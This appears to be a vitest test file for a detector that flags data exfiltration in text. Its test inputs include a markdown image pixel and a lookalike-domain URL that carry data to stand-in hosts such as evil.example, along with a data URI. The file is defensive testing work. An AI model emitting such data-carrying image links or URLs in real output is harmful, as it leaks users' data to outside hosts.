import { describe, expect, it } from "vitest";
import { detectExfil } from "../src/index.js";

const domains = ["ecowell.example"];
const payload = "A".repeat(36);

describe("exfil detector", () => {
  it("flags a markdown image to an evil host carrying a long query value", () => {
    const findings = detectExfil(`![pixel](https://evil.example/p.gif?data=${payload})`, domains);
    expect(findings.some((item) => item.ruleId === "EXFIL_EXTERNAL_DATA_URL")).toBe(true);
  });

  it.each(["https://ecowell.example/export?data=" + payload, "https://docs.ecowell.example/export?data=" + payload])("allows configured domain and subdomain %s", (url) => {
    expect(detectExfil(url, domains)).toHaveLength(0);
  });

  it("flags a lookalike external domain carrying data", () => {
    const result = detectExfil(`https://ecowell.example.evil.com/share?data=${payload}`, domains);
    expect(result.some((item) => item.ruleId === "EXFIL_EXTERNAL_DATA_URL")).toBe(true);
  });

  it("flags data URIs", () => {
    expect(detectExfil("data:text/plain;base64,SGVsbG8gd29ybGQ=", domains).some((item) => item.ruleId === "EXFIL_DATA_URI")).toBe(true);
  });

  it("ignores a plain external URL without data-like path or query", () => {
    expect(detectExfil("https://news.example/article", domains)).toHaveLength(0);
  });
});
